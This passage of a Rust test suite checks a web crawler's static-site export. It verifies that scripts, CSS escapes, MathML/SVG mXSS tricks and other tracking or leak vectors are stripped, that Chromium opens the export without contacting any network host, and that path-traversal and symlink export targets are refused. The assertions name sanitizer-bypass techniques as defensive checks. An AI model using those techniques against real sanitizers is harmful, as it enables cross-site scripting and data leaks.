        StaticMissingReason::NotCaptured,
    );
    assert_missing_contains(
        missing_list,
        "leak-src.example.invalid/app.js",
        Some(StaticResourceKind::ScriptStripped),
        StaticMissingReason::ActiveCodeRemoved,
    );
    assert_missing_contains(
        missing_list,
        "leak-css.example.invalid/theme.css",
        Some(StaticResourceKind::Stylesheet),
        StaticMissingReason::NotCaptured,
    );
    assert_missing_contains(
        missing_list,
        "leak-refresh.example.invalid/go",
        Some(StaticResourceKind::Document),
        StaticMissingReason::ExternalReferenceStripped,
    );
    assert_missing_contains(
        missing_list,
        "leak-preconnect.example.invalid",
        Some(StaticResourceKind::Other),
        StaticMissingReason::ExternalReferenceStripped,
    );
    assert_missing_contains(
        missing_list,
        "leak-srcdoc.example.invalid/s.js",
        Some(StaticResourceKind::ScriptStripped),
        StaticMissingReason::ActiveCodeRemoved,
    );
    assert_missing_contains(
        missing_list,
        "leak-srcdoc.example.invalid/p.png",
        Some(StaticResourceKind::Image),
        StaticMissingReason::NotCaptured,
    );
    assert_missing_contains(
        missing_list,
        "leak-entity-meta.example.invalid/go",
        Some(StaticResourceKind::Document),
        StaticMissingReason::ExternalReferenceStripped,
    );
    assert_missing_contains(
        missing_list,
        "leak-entity-style.example.invalid/e.png",
        Some(StaticResourceKind::Image),
        StaticMissingReason::NotCaptured,
    );
    assert_missing_contains(
        missing_list,
        "leak-entity-srcdoc.example.invalid/p.png",
        Some(StaticResourceKind::Image),
        StaticMissingReason::NotCaptured,
    );
    assert_missing_contains(
        missing_list,
        "leak-input.example.invalid/btn.png",
        Some(StaticResourceKind::Image),
        StaticMissingReason::NotCaptured,
    );
    assert_missing_contains(
        missing_list,
        "leak-imagesrcset.example.invalid/hero.png",
        Some(StaticResourceKind::Image),
        StaticMissingReason::ExternalReferenceStripped,
    );
    assert_missing_contains(
        missing_list,
        "leak-css-escape.example.invalid/esc.css",
        Some(StaticResourceKind::Stylesheet),
        StaticMissingReason::NotCaptured,
    );
    assert_missing_contains(
        missing_list,
        "leak-imageset.example.invalid/1x.png",
        Some(StaticResourceKind::Image),
        StaticMissingReason::NotCaptured,
    );
    assert_missing_contains(
        missing_list,
        "leak-svg-pi.example.invalid/pi.css",
        Some(StaticResourceKind::Stylesheet),
        StaticMissingReason::ExternalReferenceStripped,
    );
    assert_missing_contains(
        missing_list,
        "leak-svg-css.example.invalid/s.css",
        Some(StaticResourceKind::Stylesheet),
        StaticMissingReason::NotCaptured,
    );
    assert_missing_contains(
        missing_list,
        "leak-svg-pres.example.invalid/grad.svg",
        Some(StaticResourceKind::Image),
        StaticMissingReason::NotCaptured,
    );
    assert_missing_contains(
        missing_list,
        "leak-svg-xlink.example.invalid/img.png",
        Some(StaticResourceKind::Image),
        StaticMissingReason::NotCaptured,
    );
    assert_missing_contains(
        missing_list,
        "leak-svg-link.example.invalid/out",
        Some(StaticResourceKind::Document),
        StaticMissingReason::NotCaptured,
    );
    assert_missing_contains(
        missing_list,
        "leak-sc-style.example.invalid/s.png",
        Some(StaticResourceKind::Image),
        StaticMissingReason::NotCaptured,
    );
    assert_missing_contains(
        missing_list,
        "leak-f1-svg.example.invalid/a.png",
        Some(StaticResourceKind::Image),
        StaticMissingReason::NotCaptured,
    );
    assert_missing_contains(
        missing_list,
        "leak-f1-math.example.invalid/b.png",
        Some(StaticResourceKind::Image),
        StaticMissingReason::NotCaptured,
    );
    assert_missing_contains(
        missing_list,
        "leak-f2-breakout.example.invalid/d.png",
        Some(StaticResourceKind::Image),
        StaticMissingReason::NotCaptured,
    );
    assert_missing_contains(
        missing_list,
        "leak-f3b.example.invalid/i.png",
        Some(StaticResourceKind::Image),
        StaticMissingReason::NotCaptured,
    );
    assert_missing_contains(
        missing_list,
        "leak-dsd.example.invalid/i.png",
        Some(StaticResourceKind::Image),
        StaticMissingReason::NotCaptured,
    );
    assert_missing_contains(
        missing_list,
        "leak-dsd.example.invalid/c.png",
        Some(StaticResourceKind::Image),
        StaticMissingReason::NotCaptured,
    );
    assert_missing_contains(
        missing_list,
        "leak-svg-f5.example.invalid/f5.png",
        Some(StaticResourceKind::Image),
        StaticMissingReason::NotCaptured,
    );

    // Every exported file exists on disk with matching rewritten_sha256, and
    // forbidden 403 content appears nowhere in the exported folder.
    let files = result["files"].as_array().unwrap();
    let find_file = |target_url: &str| -> &Value {
        files
            .iter()
            .find(|f| f["url"].as_str() == Some(target_url))
            .unwrap_or_else(|| panic!("expected file entry for {target_url} in {files:#?}"))
    };

    for entry in files {
        let local_path = entry["local_path"].as_str().unwrap();
        let disk_bytes = std::fs::read(out_dir.join(local_path))
            .unwrap_or_else(|e| panic!("missing exported file {local_path}: {e}"));
        assert_eq!(
            sha256_hex(&disk_bytes),
            entry["rewritten_sha256"].as_str().unwrap(),
            "rewritten_sha256 mismatch for {local_path}"
        );
    }

    for path in collect_files(&out_dir) {
        let bytes = std::fs::read(&path).unwrap();
        assert!(
            !String::from_utf8_lossy(&bytes).contains("TOP-SECRET-FORBIDDEN-403"),
            "403 body leaked into {}",
            path.display()
        );
    }

    // Distinct source vs rewritten hashes on HTML & CSS, equal on binary PNG.
    let index_entry = files
        .iter()
        .find(|f| f["local_path"].as_str() == Some("index.html"))
        .unwrap();
    assert_ne!(
        index_entry["source_sha256"], index_entry["rewritten_sha256"],
        "HTML must have distinct source and rewritten hashes"
    );

    let css_entry = find_file(&css_url);
    assert_ne!(
        css_entry["source_sha256"], css_entry["rewritten_sha256"],
        "CSS with stripped @import/url() must have distinct source and rewritten hashes"
    );

    let png_entry = find_file(&png_url);
    assert_eq!(
        png_entry["source_sha256"], png_entry["rewritten_sha256"],
        "binary PNG must keep identical source and rewritten hashes"
    );
    assert_eq!(
        std::fs::read(out_dir.join(png_entry["local_path"].as_str().unwrap())).unwrap(),
        PIXEL_PNG
    );

    // Redirect source recorded on `/about`, and `#team` preserved in index.html.
    let about_entry = find_file(&about_url);
    let about_local = about_entry["local_path"].as_str().unwrap();
    let redirect_sources = about_entry["redirect_from"].as_array().unwrap();
    assert!(
        redirect_sources
            .iter()
            .any(|u| u.as_str() == Some(old_about_url.as_str())),
        "expected {old_about_url} in redirect_from: {about_entry}"
    );

    // Query variants `--q-` and unsafe `/CON/a:b?x=1` sanitization.
    let v1_local = find_file(&search_v1_url)["local_path"].as_str().unwrap();
    let v2_local = find_file(&search_v2_url)["local_path"].as_str().unwrap();
    assert!(v1_local.contains("--q-"), "v1_local={v1_local}");
    assert!(v2_local.contains("--q-"), "v2_local={v2_local}");
    assert_ne!(v1_local, v2_local);

    let unsafe_local = find_file(&unsafe_url)["local_path"].as_str().unwrap();
    assert!(unsafe_local.contains("--q-"), "unsafe_local={unsafe_local}");
    assert!(
        !unsafe_local.contains(':'),
        "unsafe colon must be sanitized: {unsafe_local}"
    );
    assert!(
        !unsafe_local
            .split('/')
            .any(|seg| seg.eq_ignore_ascii_case("con")),
        "Windows reserved segment CON must be sanitized: {unsafe_local}"
    );

    // Inspect rewritten HTML and CSS content.
    let index_html = std::fs::read_to_string(out_dir.join("index.html")).unwrap();
    let css_local = css_entry["local_path"].as_str().unwrap();
    let png_local = png_entry["local_path"].as_str().unwrap();
    assert!(!index_html.contains("<base"), "{index_html}");
    assert!(!index_html.contains("<script"), "{index_html}");
    assert!(!index_html.contains("<noscript"), "{index_html}");
    assert!(!index_html.contains("<object"), "{index_html}");
    assert!(!index_html.contains("onclick="), "{index_html}");
    assert!(!index_html.contains("javascript:"), "{index_html}");
    assert!(
        !index_html.contains("http-equiv=\"refresh\""),
        "{index_html}"
    );
    assert!(!index_html.contains("rel=\"preconnect\""), "{index_html}");
    assert!(!index_html.contains("ping="), "{index_html}");
    assert!(
        index_html.contains(&format!("href=\"{css_local}\"")),
        "base-resolved CSS link missing: {index_html}"
    );
    assert!(
        index_html.contains(&format!("src=\"{png_local}\"")),
        "base-resolved PNG img missing: {index_html}"
    );
    assert!(
        index_html.contains(&format!("href=\"{about_local}#team\"")),
        "redirect + #fragment missing: {index_html}"
    );
    assert!(
        index_html.contains(&format!("href=\"{v1_local}\""))
            && index_html.contains(&format!("href=\"{v2_local}\"")),
        "query variant links missing: {index_html}"
    );
    assert!(
        index_html.contains(&format!("href=\"{unsafe_local}\"")),
        "sanitized unsafe path link missing: {index_html}"
    );

    let rewritten_css = std::fs::read_to_string(out_dir.join(css_local)).unwrap();
    assert!(!rewritten_css.contains("@import"), "{rewritten_css}");
    assert!(!rewritten_css.contains("\\69mport"), "{rewritten_css}");
    assert!(!rewritten_css.contains("\\75rl"), "{rewritten_css}");
    assert!(
        !rewritten_css.contains("leak-css.example.invalid"),
        "{rewritten_css}"
    );
    assert!(
        !rewritten_css.contains("leak-css-escape.example.invalid"),
        "{rewritten_css}"
    );
    assert!(
        !rewritten_css.contains("leak-imageset.example.invalid"),
        "{rewritten_css}"
    );
    assert!(rewritten_css.contains("pixel.png"), "{rewritten_css}");

    assert!(!index_html.contains("imagesrcset="), "{index_html}");
    assert!(
        !index_html.contains("leak-entity-meta.example.invalid"),
        "{index_html}"
    );
    assert!(
        !index_html.contains("leak-entity-style.example.invalid"),
        "{index_html}"
    );
    assert!(
        !index_html.contains("leak-entity-srcdoc.example.invalid/x.js"),
        "{index_html}"
    );
    assert!(
        !index_html.contains("src=\"https://leak-input.example.invalid"),
        "{index_html}"
    );
    assert!(
        !index_html.contains("leak-sc-style.example.invalid"),
        "<style/> CSS URL leaked: {index_html}"
    );
    assert!(
        !index_html.contains("leak-sc-script.example.invalid"),
        "<script/> body leaked: {index_html}"
    );
    assert!(
        !index_html.contains("leak-sc-noscript.example.invalid"),
        "<noscript/> body leaked: {index_html}"
    );
    assert!(
        !index_html.contains("<img src=\"https://leak-math-mxss.example.invalid"),
        "decoded <math><style> emitted raw <img> tag: {index_html}"
    );
    assert!(
        index_html.contains("&lt;img src=\"https://leak-math-mxss.example.invalid"),
        "<math><style> should keep text-escaped markup: {index_html}"
    );
    assert!(
        !index_html.contains("leak-f1-svg.example.invalid")
            && !index_html.contains("leak-f1-math.example.invalid")
            && !index_html.contains("leak-f2-ann.example.invalid")
            && !index_html.contains("leak-f2-breakout.example.invalid")
            && !index_html.contains("leak-f3a.example.invalid")
            && !index_html.contains("leak-f3b.example.invalid/x")
            && !index_html.contains("leak-f4.example.invalid")
            && !index_html.contains("leak-dsd.example.invalid/c.png")
            && !index_html.contains("shadowrootmode")
            && !index_html.contains("src=\"https://leak-f3b.example.invalid/i.png\"")
            && !index_html.contains("leak-foster.example.invalid")
            && !index_html.to_ascii_lowercase().contains("animatecolor")
            && !index_html.contains("leak-r6-ac.example.invalid"),
        "R5/R6 HTML5/MathML/DSD vector survived in index.html: {index_html}"
    );
    assert!(
        index_html.contains(r#"</a><rect id="r6-svg-rect" width="4" height="4"></rect></svg>"#),
        "R6 missing <svg><a> must not inject <span> or truncate sibling <rect>: {index_html}"
    );
    assert!(
        index_html.contains("</mi><style>body &gt; p { color: green; }</style></math>"),
        "R6 missing <math><mi> must not inject <span> or eject <style>: {index_html}"
    );

    let quirks_local = find_file(&quirks_url)["local_path"].as_str().unwrap();
    let rewritten_quirks = std::fs::read_to_string(out_dir.join(quirks_local)).unwrap();
    assert!(
        !rewritten_quirks.contains("goodfetch-missing-badge")
            && !rewritten_quirks.contains("<span")
            && !rewritten_quirks.contains("data:image/png,@import")
            && !rewritten_quirks.contains("leak-r6-q-svg-link.example.invalid")
            && !rewritten_quirks.contains("leak-r6-q-math-link.example.invalid")
            && !rewritten_quirks.contains("leak-r6-q-iframe-link.example.invalid"),
        "R6 quirks-mode foreign badge/link vector survived: {rewritten_quirks}"
    );

    let svg_entry = find_file(&svg_url);
    assert_ne!(
        svg_entry["source_sha256"], svg_entry["rewritten_sha256"],
        "SVG with stripped PI/SMIL/CSS/url() must have distinct hashes"
    );
    let rewritten_svg =
        std::fs::read_to_string(out_dir.join(svg_entry["local_path"].as_str().unwrap())).unwrap();
    assert!(!rewritten_svg.contains("xml-stylesheet"), "{rewritten_svg}");
    assert!(!rewritten_svg.contains("<animate"), "{rewritten_svg}");
    assert!(
        !rewritten_svg.contains("leak-svg-pi.example.invalid"),
        "{rewritten_svg}"
    );
    assert!(
        !rewritten_svg.contains("leak-svg-css.example.invalid"),
        "{rewritten_svg}"
    );
    assert!(
        !rewritten_svg.contains("leak-svg-f5.example.invalid")
            && !rewritten_svg.contains("<!DOCTYPE"),
        "F5 DTD/CDATA vector survived in SVG: {rewritten_svg}"
    );
    assert!(
        !rewritten_svg.contains("leak-svg-pres.example.invalid"),
        "{rewritten_svg}"
    );
    assert!(!rewritten_svg.contains("xlink:href="), "{rewritten_svg}");
    assert!(
        rewritten_svg
            .contains("data-goodfetch-missing=\"https://leak-svg-xlink.example.invalid/img.png\""),
        "{rewritten_svg}"
    );

    // Open `file://<out>/index.html` in real Chromium with background vendor
    // traffic disabled, a counting loopback `--proxy-server`, and `--log-net-log`.
    let proxy = CountingProxy::start();
    let net_log_path = env.folder().join("static-export-netlog.json");
    let file_url = url::Url::from_file_path(out_dir.join("index.html"))
        .unwrap()
        .to_string();
    let mut owned_switches = goodfetch_engine::pinned_download::chromium_background_traffic_off();
    owned_switches.push(format!("--proxy-server={}", proxy.proxy_url()));
    owned_switches.push(format!("--log-net-log={}", net_log_path.display()));
    owned_switches.push("--virtual-time-budget=3000".to_owned());
    let switch_refs: Vec<&str> = owned_switches.iter().map(String::as_str).collect();

    let browser = chrome_for_testing_dumping_dom(
        &env,
        &cache,
        ("static.test", IpAddr::V4(Ipv4Addr::LOCALHOST)),
        &switch_refs,
        &file_url,
    )
    .expect("Chrome for Testing launches for static export");

    let mut dom = String::new();
    let mut browser_stdout = browser.child().stdout.take().unwrap();
    browser_stdout.read_to_string(&mut dom).unwrap();
    let status = browser.close_stdin_and_wait().unwrap();
    assert!(status.success(), "Chrome for Testing exited with {status}");
    assert!(
        dom.contains("Static Export Home"),
        "expected exported heading in dumped DOM: {dom}"
    );
    assert!(
        !dom.contains("data-xss"),
        "stripped inline script must never execute in Chromium: {dom}"
    );
    assert!(
        !dom.contains("<script"),
        "no script tags may remain in dumped DOM: {dom}"
    );
    assert!(
        dom.contains(r#"</a><rect id="r6-svg-rect" width="4" height="4"></rect></svg>"#),
        "Chromium DOM must keep <rect> inside <svg> after missing <svg><a>: {dom}"
    );
    assert!(
        dom.contains("</mi><style>body > p { color: green; }</style></math>")
            || dom.contains("</mi><style>body &gt; p { color: green; }</style></math>"),
        "Chromium DOM must keep <style> inside <math> without <span> breakout: {dom}"
    );

    // Also open the quirks-mode foreign-badge + `<link rel="stylesheet" href="data:...">`
    // page in real Chromium behind the same counting proxy and a separate NetLog.
    let quirks_net_log_path = env.folder().join("static-export-quirks-netlog.json");
    let quirks_file_url = url::Url::from_file_path(out_dir.join(quirks_local))
        .unwrap()
        .to_string();
    let mut quirks_switches = goodfetch_engine::pinned_download::chromium_background_traffic_off();
    quirks_switches.push(format!("--proxy-server={}", proxy.proxy_url()));
    quirks_switches.push(format!("--log-net-log={}", quirks_net_log_path.display()));
    quirks_switches.push("--virtual-time-budget=3000".to_owned());
    let quirks_switch_refs: Vec<&str> = quirks_switches.iter().map(String::as_str).collect();

    let quirks_browser = chrome_for_testing_dumping_dom(
        &env,
        &cache,
        ("static.test", IpAddr::V4(Ipv4Addr::LOCALHOST)),
        &quirks_switch_refs,
        &quirks_file_url,
    )
    .expect("Chrome for Testing launches for quirks-mode static export");

    let mut quirks_dom = String::new();
    let mut quirks_stdout = quirks_browser.child().stdout.take().unwrap();
    quirks_stdout.read_to_string(&mut quirks_dom).unwrap();
    let quirks_status = quirks_browser.close_stdin_and_wait().unwrap();
    assert!(
        quirks_status.success(),
        "Chrome for Testing quirks check exited with {quirks_status}"
    );
    assert!(
        quirks_dom.contains("QuirksSafe") && !quirks_dom.contains("goodfetch-missing-badge"),
        "quirks-mode Chromium DOM unexpected: {quirks_dom}"
    );

    // Only Chromium's two hard-wired internal sinkhole endpoints (`gaia.invalid`
    // and `components.invalid`, ADR 0043) may touch the loopback proxy; zero
    // page or external URLs (`static.test`, `*.example.invalid`, etc.) may fire.
    let unexpected_proxy_requests: Vec<String> = proxy
        .requests()
        .into_iter()
        .filter(|line| {
            let target = line.split_whitespace().nth(1).unwrap_or("");
            !(target.starts_with("components.invalid:")
                || target.starts_with("https://components.invalid/")
                || target.starts_with("http://components.invalid/")
                || target.starts_with("gaia.invalid:")
                || target.starts_with("https://gaia.invalid/")
                || target.starts_with("http://gaia.invalid/"))
        })
        .collect();
    assert!(
        unexpected_proxy_requests.is_empty(),
        "opening exported static HTML triggered unexpected proxy requests: {unexpected_proxy_requests:#?}"
    );

    let ipv6_route_probe: SocketAddr = "[2001:4860:4860::8888]:443".parse().unwrap();
    let quirks_net_log = NetLog::read(&quirks_net_log_path).expect("quirks NetLog parses cleanly");
    let quirks_non_loopback: Vec<_> = quirks_net_log
        .sockets()
        .iter()
        .filter(|socket| {
            !(socket.address.ip().is_loopback()
                || (socket.transport == SocketTransport::Udp && socket.address == ipv6_route_probe))
        })
        .collect();
    assert!(
        quirks_non_loopback.is_empty(),
        "Chromium opened non-loopback sockets on quirks-mode static HTML: {quirks_non_loopback:?}"
    );

    let net_log = NetLog::read(&net_log_path).expect("NetLog parses cleanly");
    let non_loopback: Vec<_> = net_log
        .sockets()
        .iter()
        .filter(|socket| {
            !(socket.address.ip().is_loopback()
                || (socket.transport == SocketTransport::Udp && socket.address == ipv6_route_probe))
        })
        .collect();
    assert!(
        non_loopback.is_empty(),
        "Chromium opened non-loopback sockets while viewing exported static HTML: {non_loopback:?}"
    );
}

/// Atomic whole-folder switch contracts: cross-linked prior output preserves
/// external symlink/hardlink targets, bad target paths (file/symlink/`..`)
/// refuse pre-switch with `path_not_writable`, deterministic `$/cancel` on
/// `static_export.save_as` (0 credits) cancels cleanly with `call_cancelled`,
/// and a `0o300` parent directory raises post-switch `file_write_failed`
/// (`replaced: true, durability: "uncertain", side: "program", retryable: false`)
/// without rolling back (#4867, ADR 0116).
/// Covers: `operation:run.export_static`, `operation:static_export.save_as`
#[test]
fn static_export_atomic_switch_cross_linked_bad_paths_cancel_and_post_switch_eacces() {
    let env = TestEnv::new();
    let fixture = build_simple_fixture();
    let seeds = vec![
        fixture.url("/"),
        fixture.url("/page-two"),
        fixture.url("/assets/pixel.png"),
    ];

    let mut engine = attached(&env);
    crawl_warc_run(&mut engine, "static-atomic", &seeds);
    drop(fixture);

    // 1. Cross-linked prior output: external symlink and hardlink untouched.
    let work = env.folder().join("atomic-work");
    std::fs::create_dir_all(&work).unwrap();
    let outside = work.join("outside");
    std::fs::create_dir_all(&outside).unwrap();
    let precious = outside.join("precious.txt");
    let shared_outside = outside.join("shared.txt");
    std::fs::write(&precious, b"keep-me").unwrap();
    std::fs::write(&shared_outside, b"original-hardlink").unwrap();

    let target = work.join("published");
    std::fs::create_dir_all(&target).unwrap();
    #[cfg(unix)]
    std::os::unix::fs::symlink(&outside, target.join("linked-dir")).unwrap();
    std::fs::hard_link(&shared_outside, target.join("shared.txt")).unwrap();
    std::fs::write(target.join("index.html"), b"old-index").unwrap();

    let switched = engine.call(
        "switch-cross-linked",
        "run.export_static",
        &json!({
            "run_id": "static-atomic",
            "path": target.display().to_string(),
        }),
        &mut |_| None,
    );
    assert!(switched.get("result").is_some(), "{switched}");
    assert_eq!(switched["result"]["written"], json!(true));
    assert_eq!(
        sorted_dir_names(&work),
        vec!["outside".to_owned(), "published".to_owned()],
        "no leftover .partial siblings after switch"
    );
    assert!(!target.join("linked-dir").exists());
    assert!(!target.join("shared.txt").exists());
    assert!(
        std::fs::read_to_string(target.join("index.html"))
            .unwrap()
            .contains("Simple Static Site")
    );
    assert_eq!(std::fs::read(&precious).unwrap(), b"keep-me");
    assert_eq!(
        std::fs::read(&shared_outside).unwrap(),
        b"original-hardlink"
    );

    // 2. Bad paths refused pre-switch with `path_not_writable`, prior intact.
    let file_target = work.join("regular-file");
    std::fs::write(&file_target, b"do-not-overwrite").unwrap();
    let file_err = engine.call(
        "bad-file",
        "run.export_static",
        &json!({
            "run_id": "static-atomic",
            "path": file_target.display().to_string(),
        }),
        &mut |_| None,
    );
    assert_eq!(
        file_err["error"]["data"]["code"],
        json!("path_not_writable"),
        "{file_err}"
    );
    assert_eq!(std::fs::read(&file_target).unwrap(), b"do-not-overwrite");

    let traversal_err = engine.call(
        "bad-traversal",
        "run.export_static",
        &json!({
            "run_id": "static-atomic",
            "path": work.join("../escape").display().to_string(),
        }),
        &mut |_| None,
    );
    assert_eq!(
        traversal_err["error"]["data"]["code"],
        json!("path_not_writable"),
        "{traversal_err}"
    );

    #[cfg(unix)]
    {
        let link_dest = work.join("symlink-dest");
        std::os::unix::fs::symlink(&outside, &link_dest).unwrap();
        let symlink_err = engine.call(
            "bad-symlink",
            "run.export_static",
            &json!({
                "run_id": "static-atomic",
                "path": link_dest.display().to_string(),
            }),
            &mut |_| None,
        );
        assert_eq!(
            symlink_err["error"]["data"]["code"],
            json!("path_not_writable"),
            "{symlink_err}"
        );
        assert!(
            std::fs::symlink_metadata(&link_dest)
                .unwrap()
                .file_type()
                .is_symlink()
        );
        assert_eq!(std::fs::read(&precious).unwrap(), b"keep-me");
    }

    // 3. Deterministic cancel: `static_export.save_as` without `path` blocks on
    //    0 `$/credit` and cancels immediately on `$/cancel`.
    let staged = engine.call(
        "stage",
        "run.export_static",
        &json!({ "run_id": "static-atomic" }),
        &mut |_| None,
    );
    assert_eq!(staged["result"]["written"], json!(false), "{staged}");
    let export_id = staged["result"]["export_id"].as_str().unwrap().to_owned();

    engine.send(&json!({
        "jsonrpc": "2.0",
        "id": "cancel-save",
        "method": "static_export.save_as",
        "params": { "export_id": export_id },
    }));
    engine.send(&json!({
        "jsonrpc": "2.0",
        "method": "$/cancel",
        "params": { "id": "cancel-save" },
    }));
    let cancel_reply = loop {
        let message = engine
            .next()
            .expect("engine closed before replying to cancelled static_export.save_as");
        if message["id"] == "cancel-save" {
            break message;
        }
    };
    assert_eq!(
        cancel_reply["error"]["data"]["code"],
        json!("call_cancelled"),
        "{cancel_reply}"
    );
    assert_eq!(
        cancel_reply["error"]["data"]["by"],
        json!("client"),
        "{cancel_reply}"
    );

    // 4. `0o300` parent directory: switch succeeds, parent fsync fails `EACCES`
    //    with `replaced: true, durability: "uncertain", side: "program", retryable: false`,
    //    and no rollback occurs.
    #[cfg(unix)]
    {
        use std::os::unix::fs::{MetadataExt as _, PermissionsExt as _};

        if std::fs::metadata(env.folder()).unwrap().uid() != 0 {
            let write_only = env.folder().join("write-only-parent");
            std::fs::create_dir_all(&write_only).unwrap();
            let _restore = RestoreMode(write_only.clone());
            let prior = write_only.join("export");
            std::fs::create_dir_all(&prior).unwrap();
            std::fs::write(prior.join("index.html"), b"prior-v1").unwrap();

            std::fs::set_permissions(&write_only, std::fs::Permissions::from_mode(0o300)).unwrap();

            let eacces = engine.call(
                "save-eacces",
                "static_export.save_as",
                &json!({
                    "export_id": export_id,
                    "path": prior.display().to_string(),
                }),
                &mut |_| None,
            );
            std::fs::set_permissions(&write_only, std::fs::Permissions::from_mode(0o700)).unwrap();

            assert_post_switch_eacces_error(&eacces["error"]["data"]);
            assert!(
                std::fs::read_to_string(prior.join("index.html"))
                    .unwrap()
                    .contains("Simple Static Site"),
                "post-switch EACCES must NOT roll back the switched export"
            );
            assert_eq!(
                sorted_dir_names(&write_only),
                vec!["export".to_owned()],
                "no leftover .partial siblings after post-switch EACCES"
            );
        }
    }

    assert!(engine.finished());
}

/// On Linux, `goodfetch-foxhound run export-static --attached --json` targeting
/// a full tmpfs fails before switch with exit code 14 (`file_write_failed`,
/// `os_code: "ENOSPC"`, `replaced: false`, `side: "program"`), preserving prior
/// output and leaving zero `.partial` siblings inside the mounted tmpfs (#4867).
#[cfg(target_os = "linux")]
#[test]
fn static_export_linux_full_disk_fails_before_switch_and_preserves_prior_output() {
    const TMPFS_SIZE: u64 = 64 * 1024;

    let env = TestEnv::new();
    let fixture = build_simple_fixture();
    let seeds = vec![
        fixture.url("/"),
        fixture.url("/page-two"),
        fixture.url("/assets/pixel.png"),
    ];

    let mut engine = attached(&env);
    crawl_warc_run(&mut engine, "static-enospc", &seeds);
    assert!(engine.finished());
    drop(fixture);

    let mount_dir = env.folder().join("full-mount");
    let prior = mount_dir.join("site");
    std::fs::create_dir_all(&prior).unwrap();
    std::fs::write(prior.join("index.html"), b"prior-intact").unwrap();
    // Fill 15 of 16 4 KiB pages (with prior/index.html taking the 16th page)
    // so the 64 KiB tmpfs has zero free pages when staging starts.
    std::fs::write(mount_dir.join("filler"), vec![0_u8; 60 * 1024]).unwrap();

    // Run inside the tmpfs mount namespace, capturing both Foxhound's exit/JSON
    // and verifying prior output + zero `.partial` leftovers before the tmpfs
    // dissolves on process exit.
    let script = r#"
        foxhound="$1"
        mount_dir="$2"
        target="$3"
        out_file="$4"
        set +e
        "$foxhound" run export-static static-enospc --attached --out "$target" --json >"$out_file" 2>/dev/null
        rc=$?
        set -e
        prior_body=$(cat "$target/index.html")
        if [ "$prior_body" != "prior-intact" ]; then
            echo "PRIOR_CORRUPTED:$prior_body" >&2
            exit 98
        fi
        partials=$(find "$mount_dir" -maxdepth 1 -name '*.partial*' | wc -l | tr -d ' ')
        if [ "$partials" != "0" ]; then
            echo "PARTIAL_LEAKED:$partials" >&2
            exit 99
        fi
        exit "$rc"
    "#;
    let captured_stdout = env.folder().join("enospc-cli-stdout.json");
    let output = goodfetch_test_support::tmpfs_mounted(&env, &mount_dir, TMPFS_SIZE, "sh")
        .args(["-eu", "-c", script, "sh"])
        .arg(FOXHOUND)
        .arg(&mount_dir)
        .arg(&prior)
        .arg(&captured_stdout)
        .stdin(Stdio::null())
        .output()
        .expect("tmpfs_mounted runs");

    let body = std::fs::read_to_string(&captured_stdout).unwrap_or_default();
    assert_eq!(
        output.status.code(),
        Some(14),
        "expected exit 14 (ENOSPC), got {:?}\nstdout-file: {body}\nstderr: {}",
        output.status.code(),
        String::from_utf8_lossy(&output.stderr)
    );
    let failed: Value =
        serde_json::from_str(&body).unwrap_or_else(|e| panic!("invalid CLI JSON ({e}): {body:?}"));
    assert_eq!(
        failed["error"]["code"],
        json!("file_write_failed"),
        "{failed}"
    );
    assert_eq!(failed["error"]["os_code"], json!("ENOSPC"), "{failed}");
    assert!(
        !failed["error"]
            .get("replaced")
            .and_then(Value::as_bool)
            .unwrap_or(false),
        "pre-switch ENOSPC must not report replaced=true: {failed}"
    );
    assert_eq!(failed["error"]["side"], json!("program"), "{failed}");
}

/// Surface parity across CLI (`--attached` & `--daemon`, `--json`, exit 13 bad
/// path, exit 14 `0o300` post-switch `EACCES`) and Rust SDK (async + blocking,
/// Linked/Attached + Daemon, `CrawlRun::export_static` + `CrawlRunView::export_static`
/// + `StaticExport::save_as`) (#4867).
///
/// Covers: `command:run.export-static`, `operation:run.export_static`, `operation:static_export.save_as`
#[test]
fn static_export_cli_and_rust_sdk_parity_attached_and_daemon() {
    let env = TestEnv::new();
    let fixture = build_simple_fixture();
    let root_url = fixture.url("/");

    // 1. Async Rust SDK (Linked/Attached): run a crawl with WARC enabled, drop
    //    fixture, then export via `CrawlRun::export_static` (direct path + staged
    //    `save_as`) and `CrawlRunView::export_static`.
    let runtime = real_time_runtime();
    let sdk_linked_direct = env.folder().join("sdk-async-linked-direct");
    let sdk_linked_staged = env.folder().join("sdk-async-linked-staged");
    let sdk_linked_view = env.folder().join("sdk-async-linked-view");
    let run_id_str = "static-parity-run";

    let manifest_sha = runtime.block_on(async {
        let foxhound = Foxhound::connect(
            ConnectOptions::default()
                .engine(EngineChoice::Linked)
                .environment(env.env_os()),
        )
        .await
        .unwrap();

        let mut crawl = Crawl::new();
        let label = crawl.label::<()>("page").unwrap();
        let out: Dataset<BTreeMap<String, String>> = crawl.dataset("pages").unwrap();
        let out_handle = out.clone();
        crawl
            .handle(&label, move |ctx: CrawlContext<()>| {
                let ds = out_handle.clone();
                async move {
                    ctx.push(
                        &ds,
                        &BTreeMap::from([("url".to_owned(), ctx.url().to_owned())]),
                    )
                    .await?;
                    Ok(())
                }
            })
            .unwrap();

        let settings = Settings::new()
            .set(fetch::TIER, fetch::Tier::Http)
            .set(
                network::RESOLVE,
                BTreeMap::from([("static.test".to_owned(), vec!["127.0.0.1".to_owned()])]),
            )
            .set(
                egress::PRIVATE_RANGES,
                vec!["127.0.0.1/32".to_owned(), "static.test".to_owned()],
            )
            .set(politeness::domain::DELAY, Some(Duration::ZERO))
            .set(site_preferences::RESPECT_ROBOTS_TXT, false)
            .set(consent::HANDLING, consent::Handling::Off)
            .set(crawl_settings::retry::MAX, 0)
            .set(warc::ENABLED, true)
            .set(warc::CONTENT, warc::Content::All);

        let run_id = RunId::parse(run_id_str).unwrap();
        let started = foxhound
            .start_crawl(&crawl, vec![Seed::new(&root_url, &label, ())])
            .run_id(&run_id)
            .settings(settings)
            .await
            .unwrap();
        let served = crawl.serve(&started).await.unwrap();
        assert_eq!(served.report.lifecycle, Lifecycle::Finished);

        // Drop fixture BEFORE exporting.
        drop(fixture);

        let direct = started
            .export_static()
            .path(&sdk_linked_direct)
            .await
            .unwrap();
        assert!(direct.written());
        assert_eq!(direct.entry_point(), "index.html");
        verify_folder_manifest(&sdk_linked_direct, direct.manifest_sha256());

        let staged = started.export_static().await.unwrap();
        assert!(!staged.written());
        let saved = staged.save_as(&sdk_linked_staged).await.unwrap();
        assert!(saved.written);
        assert_eq!(saved.manifest_sha256, direct.manifest_sha256());
        verify_folder_manifest(&sdk_linked_staged, &saved.manifest_sha256);

        let view = foxhound.open_crawl_run(&run_id).unwrap();
        let via_view = view.export_static().await.unwrap();
        let saved_view = via_view.save_as(&sdk_linked_view).await.unwrap();
